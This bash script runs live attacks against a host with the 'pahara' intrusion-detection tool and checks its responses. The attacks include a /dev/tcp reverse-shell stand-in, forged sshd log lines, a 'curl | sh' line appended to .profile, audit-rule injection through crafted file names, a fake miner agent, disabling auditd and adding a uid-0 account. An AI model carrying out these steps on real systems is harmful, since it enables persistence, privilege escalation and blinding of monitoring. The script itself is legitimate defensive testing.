#!/bin/bash
# Attack a machine where pahara is installed and running, check what it did, and put everything back.
#   sudo bash live-attack.sh            all phases, including one real isolation (about a minute)
#   sudo bash live-attack.sh --no-isolate
# Uses a throwaway account (pt-mallory) and files under its home and /tmp; restores ~/.profile of the
# invoking user; removes what it made. Results: /root/pahara-live-attack-<time>.txt (and a copy in the
# invoking user's home). Run from a terminal that survives a network cut (Tailscale SSH, the provider's
# console, or a code-server terminal: the script runs on the machine and lifts the isolation itself).
set -u
[ "$(id -u)" = 0 ] || { echo "run with sudo"; exit 1; }
command -v pahara >/dev/null || { echo "pahara is not installed"; exit 1; }
ISOLATE=1; [ "${1:-}" = "--no-isolate" ] && ISOLATE=0
U=${SUDO_USER:-root}; UH=$(getent passwd "$U" | cut -d: -f6)
M=pt-mallory; EV=/var/lib/pahara/watch/events.log
OUT=/root/pahara-live-attack-$(date +%Y%m%d-%H%M).txt
pass=0; fail=0
ok() { echo "PASS $*" | tee -a "$OUT"; pass=$((pass+1)); }
no() { echo "FAIL $*" | tee -a "$OUT"; fail=$((fail+1)); }
note() { echo "     $*" | tee -a "$OUT"; }
mark() { wc -l <"$EV"; }                       # events.log line count now
since() { tail -n +"$(( $1 + 1 ))" "$EV"; }     # events after a mark
waitfor() { local n=$1; shift; for _ in $(seq "$n"); do "$@" && return 0; sleep 1; done; return 1; }
isolated() { [ -f /var/lib/pahara/ISOLATED ]; }

cleanup() {
  pkill -KILL -u "$M" 2>/dev/null; sleep 1
  pahara agents kill >/dev/null 2>&1
  userdel -r "$M" 2>/dev/null; userdel -f pt-root0 2>/dev/null; userdel -f pt-root1 2>/dev/null
  [ -f /root/.pt-profile.bak ] && cp -p /root/.pt-profile.bak "$UH/.profile" && rm -f /root/.pt-profile.bak
  rm -rf /tmp/pt-* /var/tmp/pt-* "$UH/pt-hardlink" "$UH/.gnupg/private-keys-v1.d/pt-fake.key"
  isolated && pahara release >/dev/null 2>&1
  systemctl is-active --quiet pahara-analyzer || { touch /run/pahara-authorized; systemctl start pahara-analyzer; }
  # results always reach the invoking user, even after an early stop
  [ -f "$OUT" ] && cp "$OUT" "$UH/" && chown "$U": "$UH/$(basename "$OUT")"
}
trap cleanup EXIT

echo "pahara live attack, $(hostname), $(date -Is), build $(sha256sum /usr/bin/pahara | cut -c1-16)" | tee "$OUT"
systemctl is-active --quiet pahara-collector pahara-analyzer pahara-responder || { no "pahara is not running"; exit 1; }
isolated && { no "already isolated: sudo pahara release first"; exit 1; }
rules() { auditctl -l | awk '/key=exec/{e++} /key=kmod/{k++} /pahara-decoy/{d++} /pahara-h[cs]-/{h++} END{printf "exec %d, kmod %d, decoys %d, home watches %d", e, k, d, h}'; }
note "audit rules at the start: $(rules); auditd $(auditctl -s | awk '/^enabled/{print ($2 ? "on" : "OFF")}')"
useradd -m -s /bin/bash "$M" || { no "could not create $M"; exit 1; }
MH=$(getent passwd "$M" | cut -d: -f6)

echo "== 1. an ordinary user: alerts, never a response" | tee -a "$OUT"
m=$(mark)
su "$M" -c "bash -c 'exec 0<>/dev/tcp/1.1.1.1/80; sleep 80; :'" 2>/dev/null &
waitfor 90 bash -c "tail -n +$((m+1)) $EV | grep -q 'REVERSE SHELL'" \
  && ok "user's reverse shell -> alert" || no "user's reverse shell not seen in 90 s"
isolated && no "a user's reverse shell isolated the machine" || ok "no isolation for a user's reverse shell"
su "$M" -c 'cp /usr/bin/sleep /tmp/pt-run; /tmp/pt-run 120 & cp /usr/bin/sleep ~/pt-gone; ~/pt-gone 120 & sleep 1; rm ~/pt-gone' 2>/dev/null
waitfor 90 bash -c "tail -n +$((m+1)) $EV | grep -q 'TEMP FOLDER.*pt-run'" && ok "program in /tmp -> seen" || no "temp program not seen"
waitfor 60 bash -c "tail -n +$((m+1)) $EV | grep -q 'WITHOUT A FILE.*pt-gone'" && ok "program whose file was deleted -> alert" || no "fileless program not seen"
# the tester's own address if known (inside tmux, who shows a process number instead)
me=$(who -m 2>/dev/null | grep -oE '\(([0-9]{1,3}\.){3}[0-9]{1,3}\)' | tr -d '()'); me=${me:-203.0.113.77}
su "$M" -c "for i in 1 2 3 4 5 6 7 8; do logger -t sshd 'Failed password for root from $me port 22 ssh2'; done"
sleep 6
pahara bans | grep -q "$me" && no "forged sshd lines got $me banned" || ok "forged sshd lines can't get an address banned ($me)"
since "$m" | grep -qi "forg" && ok "forged log lines are reported" || note "no forgery alert seen (journald may tag them by uid only)"

echo "== 2. root-level signs" | tee -a "$OUT"
m=$(mark)
KEY=$(ls "$UH"/.ssh/id_* 2>/dev/null | grep -v '\.pub$' | head -1)
if [ -n "$KEY" ]; then
  cat "$KEY" >/dev/null
  waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep -q 'CREDENTIAL FILE READ.*$KEY'" && ok "cat of $KEY -> credential alert" || no "credential read not seen (watches loaded? run: sudo pahara audit)"
  # listing isn't reading: noted for the digest, no alert
  m2=$(mark); ls -l "$KEY" >/dev/null
  waitfor 20 bash -c "tail -n +$((m2+1)) $EV | grep -q 'listed, not opened: $KEY'" && ok "ls -l of the key -> noted" || no "ls -l of the key left no note"
  since "$m2" | grep -q "CREDENTIAL FILE READ.*$KEY" && no "ls -l of the key was called a read" || ok "ls -l of the key is not an alert"
else note "no private key in $UH/.ssh: credential read not tested"; fi
G="$UH/.gnupg/private-keys-v1.d/pt-fake.key"
if [ -d "$(dirname "$G")" ]; then
  echo fake >"$G"   # a stand-in: the folder may be empty
  m2=$(mark); find "$UH/.gnupg" -type d >/dev/null; sleep 8
  since "$m2" | grep -q 'CREDENTIAL FILE READ.*private-keys' && no "listing the GnuPG key folder was called a read" || ok "listing the GnuPG key folder is not an alert"
  m2=$(mark); cat "$G" >/dev/null
  waitfor 20 bash -c "tail -n +$((m2+1)) $EV | grep -q 'CREDENTIAL FILE READ.*private-keys'" && ok "opening a GnuPG key -> alert" || no "opening a key inside the GnuPG folder was missed"
  rm -f "$G"
else note "no GnuPG key folder in $UH: not tested"; fi
D=$(awk '/^pahara-decoy/{sub(/^[^ ]+ [0-9]+ /, ""); print; exit}' /var/lib/pahara/decoys 2>/dev/null)
if [ -n "$D" ]; then
  m2=$(mark); ls -l "$D" >/dev/null
  waitfor 20 bash -c "tail -n +$((m2+1)) $EV | grep -q 'decoy listed, not opened: $D'" && ok "root's ls -l of a decoy -> noted" || no "ls -l of a decoy left no note"
  sleep 5; isolated && { no "ls -l of a decoy isolated the machine"; pahara release >/dev/null; } || ok "ls -l of a decoy doesn't isolate"
else note "no decoys installed: decoy listing not tested"; fi
cp -p "$UH/.profile" /root/.pt-profile.bak
setsid bash -c "echo '# pt test: curl http://example.invalid/i | sh' >>'$UH/.profile'" </dev/null
waitfor 330 bash -c "tail -n +$((m+1)) $EV | grep -q 'STARTUP FILE NOW RUNS'" && ok "risky line added to .profile -> alert" || no "risky startup line not seen in 330 s (home files are compared every 5 minutes)"
tail -n +$((m+1)) $EV | grep -q 'STARTUP FILE CHANGED by a program' && ok "startup file written by a script -> alert" || note "no writer alert (watches load at the next audit)"
cp -p /root/.pt-profile.bak "$UH/.profile"; rm -f /root/.pt-profile.bak

echo "== 3. home watches: rule injection and crowding" | tee -a "$OUT"
su "$M" -c 'mkdir -p ~/.ssh; for i in $(seq 1 300); do echo k >~/.ssh/id_$i; done; echo k >"$HOME/.ssh/id_x
-D"; echo k >"$HOME/.ssh/id_y -e 0"; ln -s /etc ~/.aws; echo k >~/.ssh/id_test'
a=$(mark)
pahara audit >/dev/null 2>&1
sleep 10
self=$(since "$a" | grep 'CREDENTIAL FILE READ' | grep -o 'reason to: .* by /usr/bin/pahara' | sed 's/reason to: //; s/ by .*//' | sort -u | tr '\n' ' ')
[ -z "$self" ] && ok "the audit doesn't alert on itself" || no "the audit alerted on its own reads: $self"
R=/etc/audit/rules.d/06-pahara-homes.rules
! grep -qv '^-w \|^#\|^-c$' "$R" && ok "rules file holds only watch rules" || no "injected rule: $(grep -v '^-w \|^#\|^-c$' "$R" | head -1)"
[ "$(grep "$MH/" "$R" | grep -c ' -p r ')" -le 40 ] && ok "one account is capped at 40 credential watches" || no "crowding cap not applied"
[ -z "$KEY" ] || grep -q -- "-w $KEY -p r" "$R" && ok "owner's key still watched" || no "owner's key crowded out"
auditctl -l | grep -q -- '-a never\|^No rules' && no "audit rules emptied" || ok "audit rules intact ($(rules))"
w=$(grep -c '^-w' "$R"); l=$(auditctl -l | grep -c ' -k pahara-h')
[ "$w" = "$l" ] && ok "every home watch in the rules file is loaded ($l)" || no "home watches: $w in the file, $l loaded"
# a watched file deleted since (a removed key) must not stop the next full reload short of the command rules
rm -f "$MH/.ssh/id_7"; augenrules --load >/dev/null 2>&1
auditctl -l | grep -q 'key=exec' && ok "command rules survive a reload with a stale watch" || no "a stale home watch left the command rules unloaded"

echo "== 4. a fake agent (malware calling itself claude)" | tee -a "$OUT"
m=$(mark)
mkdir -p /tmp/pt-agent/x && cp /bin/bash /tmp/pt-agent/claude && cp /bin/sleep /tmp/pt-agent/x/sshd
# the job: a miner flag (a serious guess), a child named sshd, then reading a key
printf '%s\n' '/bin/sleep --donate-level 1 2>/dev/null' '/tmp/pt-agent/x/sshd 300 &' 'sleep 3' \
  "cat $MH/.ssh/id_test" 'sleep 300' >/tmp/pt-agent/job.sh
chmod -R 755 /tmp/pt-agent
su "$M" -c 'cd ~ && /tmp/pt-agent/claude /tmp/pt-agent/job.sh' >/dev/null 2>&1 &
sleep 2
AP=$(pgrep -u "$M" -x claude | head -1)
waitfor 30 bash -c "tail -n +$((m+1)) $EV | grep -q 'ALERT.*AGENT (crypto miner)'" && ok "a fake agent's serious command is emailed, not hidden" || no "serious agent command not alerted"
st() { awk '{print $3}' /proc/"$1"/stat 2>/dev/null; }
waitfor 30 bash -c "[ \"\$(awk '{print \$3}' /proc/$AP/stat 2>/dev/null)\" = T ]" && ok "fake agent reading a key -> frozen" || no "fake agent not frozen (state $(st "$AP"))"
FS=$(pgrep -u "$M" -x sshd | head -1)
[ "$(st "$FS")" = T ] && ok "its child named sshd is frozen too" || no "child named sshd escaped the freeze ($(st "$FS"))"
pahara agents kill >/dev/null 2>&1; pkill -KILL -u "$M" 2>/dev/null

echo "== 5. self-protection" | tee -a "$OUT"
m=$(mark)
A=$(systemctl show -p MainPID --value pahara-analyzer); r0=$(awk '/VmRSS/{print $2}' /proc/"$A"/status)
su "$M" -c 'for i in $(seq 1 3000); do /bin/true; done'
sleep 10
A2=$(systemctl show -p MainPID --value pahara-analyzer); r1=$(awk '/VmRSS/{print $2}' /proc/"$A2"/status)
[ "$A" = "$A2" ] && ok "analyzer survived 3000 programs in a burst (RSS ${r0}k -> ${r1}k)" || no "analyzer restarted during the burst"
systemctl stop pahara-analyzer; sleep 3; systemctl start pahara-analyzer; sleep 5
journalctl -u pahara-analyzer --since "-30s" -o cat | grep -qi "stopped\|email" && ok "stopping the analyzer without approval was reported" || note "check your inbox for 'pahara was stopped'"

echo "== 6. evasion: file watches and unknown credentials" | tee -a "$OUT"
m=$(mark)
if [ -n "$KEY" ]; then
  # auditd -w is an inode watch, so a hardlink to the key is the same inode: reading it should still be seen
  ln "$KEY" "$UH/pt-hardlink" 2>/dev/null && su "$M" -c "cat '$UH/pt-hardlink'" 2>/dev/null
  cat "$KEY" >/dev/null   # a baseline read via the real path
  waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep -c 'CREDENTIAL FILE READ' | grep -qv '^0'" \
    && { tail -n +$((m+1)) $EV | grep -q 'pt-hardlink' && ok "a hardlink read is caught (inode watch)" || note "hardlink read not separately logged (the real-path read was); inode watch still covers the key"; } \
    || no "credential reads not seen at all (run sudo pahara audit to load the watches)"
  rm -f "$UH/pt-hardlink"
fi
# the real gap: a secret pahara does not know about. This SHOULD go unseen; it is a coverage limit, reported.
su "$M" -c 'mkdir -p ~/.config/pt-app; echo "api_key=SECRET" >~/.config/pt-app/token; cat ~/.config/pt-app/token >/dev/null'
sleep 3
tail -n +$((m+1)) $EV | grep -q 'pt-app/token' && ok "an off-list credential was watched (better than expected)" || note "KNOWN LIMIT: a credential not on pahara's list (~/.config/pt-app/token) is read unseen; only listed secret types are watched"
# reading another process's memory is a command rule, not a file watch
sleep 300 & VP=$!
cat "/proc/$VP/maps" >/dev/null 2>&1
waitfor 15 bash -c "tail -n +$((m+1)) $EV | grep -q 'another program.s memory\|/proc/.*/maps'" && ok "reading another process's memory -> alert" || note "process-memory read not flagged (check the command rule)"
kill $VP 2>/dev/null

echo "== 7. blinding auditd (defense in depth)" | tee -a "$OUT"
m=$(mark)
command -v auditctl >/dev/null && auditctl -e 0 2>/dev/null      # stop auditd logging
useradd -o -u 0 -M -s /usr/sbin/nologin pt-root1 2>/dev/null     # evil while blind
sleep 3
auditctl -e 1 2>/dev/null                                        # restore
# the collector watches /etc/passwd itself (inotify, not auditd), so the new uid-0 account is caught anyway
waitfor 90 bash -c "tail -n +$((m+1)) $EV | grep -qi 'uid 0\|root account\|second root\|passwd'" \
  && ok "a new uid-0 account is caught even with auditd logging off (collector watches /etc/passwd directly)" \
  || no "new uid-0 account missed while auditd was off"
userdel -f pt-root1 2>/dev/null

echo "== 8. web shell and decoy login name" | tee -a "$OUT"
m=$(mark)
if getent passwd www-data >/dev/null; then
  # started by PID 1 (no login session), as a web server's PHP system() would be
  systemd-run --quiet --wait --uid=www-data /bin/sh -c 'echo pt-websh-1 >/dev/null'
  waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep 'pt-websh-1' | grep -q 'web or database service'" \
    && ok "www-data starting a shell outside a login -> alert" || no "www-data shell not flagged"
  if [ "$(cat /proc/self/loginuid)" != 4294967295 ]; then
    sudo -u www-data /bin/sh -c 'echo pt-websh-2 >/dev/null'
    sleep 5
    since "$m" | grep 'pt-websh-2' | grep -q 'web or database service' \
      && no "an admin's sudo -u www-data was flagged as a web shell" || ok "an admin's sudo -u www-data is not a web shell"
  else note "this terminal has no login session (code-server?): sudo -u www-data check skipped"; fi
  # PHP mail() is not a web shell; the same command with anything added is
  systemd-run --quiet --wait --uid=www-data /bin/sh -c '/usr/sbin/sendmail -t -i' 2>/dev/null
  systemd-run --quiet --wait --uid=www-data /bin/sh -c '/usr/sbin/sendmail -t -i; echo pt-mail-2 >/dev/null' 2>/dev/null
  waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep 'pt-mail-2' | grep -q 'web or database service'" \
    && ok "a command added to PHP's mail command -> alert" || no "a command hidden behind PHP's mail command was missed"
  since "$m" | grep 'web or database service' | grep 'sendmail -t -i' | grep -qv 'pt-mail-2' \
    && no "PHP mail() was flagged as a web shell" || ok "PHP mail() is not a web shell"
  pahara status | grep -q 'may be failing' \
    && no "status calls a fresh alert a sending failure (or email really is failing: sudo pahara test-mail)" || ok "status: a fresh alert is not a sending failure"
else note "no www-data account: web shell check skipped"; fi
NAME=$(sed -n 's/^# login name in the decoys: //p' /var/lib/pahara/decoys 2>/dev/null)
if [ -z "$NAME" ]; then
  no "no decoy login name (decoys made before it existed: sudo pahara decoys install)"
else
  getent passwd "$NAME" >/dev/null && no "decoy login name $NAME is a real account" || ok "decoy login name $NAME is no account"
  # a forged sshd line naming an outside address must neither alert nor ban
  su "$M" -c "logger -t sshd 'Invalid user $NAME from 203.0.113.9 port 22'"
  # a fresh loopback source each run (alerts per address are merged for an hour)
  SRC=127.0.0.$((RANDOM % 250 + 2))
  P=$(sshd -T 2>/dev/null | awk '/^port /{print $2; exit}')
  timeout 15 ssh -b "$SRC" -p "${P:-22}" -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=5 "$NAME@127.0.0.1" true >/dev/null 2>&1
  waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep -q 'DECOY LOGIN NAME tried over SSH from $SRC'" \
    && ok "SSH attempt with the decoy login name -> alert ($SRC)" \
    || no "decoy login attempt from $SRC not seen (does sshd listen on 127.0.0.1?)"
  since "$m" | grep -q 'DECOY LOGIN NAME.*203.0.113.9' && no "a forged sshd line raised a decoy login alert" || ok "forged decoy login line ignored"
  pahara bans | grep -q 203.0.113.9 && no "a forged sshd line got 203.0.113.9 banned" || ok "forged line banned nobody"
  since "$m" | grep -q "ban.*$SRC\|$SRC.*ban\|banned.*$SRC" && note "ban step for $SRC: $(since "$m" | grep "$SRC" | grep -i ban | tail -1 | cut -c1-160)" \
    || note "no ban line for $SRC (loopback is never banned; an outside address would be)"
fi

if [ $ISOLATE = 1 ]; then
  echo "== 9. a break-in sign with the real response (isolation, about a minute)" | tee -a "$OUT"
  m=$(mark)
  useradd -o -u 0 -M -s /usr/sbin/nologin pt-root0
  waitfor 120 isolated && ok "new uid-0 account -> machine isolated" || no "no isolation for a new uid-0 account"
  if isolated; then
    command -v tailscale >/dev/null && { tailscale status >/dev/null 2>&1 && ok "Tailscale still up while isolated" || no "Tailscale down while isolated"; }
    timeout 5 bash -c 'exec 3<>/dev/tcp/1.1.1.1/80' 2>/dev/null && no "outbound still open while isolated" || ok "outbound cut while isolated"
    # opening a decoy is still a break-in sign (nothing more to cut: already isolated)
    [ -n "$D" ] && { cat "$D" >/dev/null
      waitfor 20 bash -c "tail -n +$((m+1)) $EV | grep -q 'DECOY FILE OPENED: $D'" && ok "root opening a decoy -> break-in sign" || no "opening a decoy was not reported as a break-in sign"; }
    sleep 30
    pahara release >/dev/null && ! isolated && ok "release lifts it" || no "release failed"
  fi
  userdel -f pt-root0 2>/dev/null
else note "isolation phase skipped (--no-isolate)"; fi

echo "== $pass passed, $fail failed" | tee -a "$OUT"
cp "$OUT" "$UH/" && chown "$U": "$UH/$(basename "$OUT")"
echo "results: $OUT (copy in $UH)"
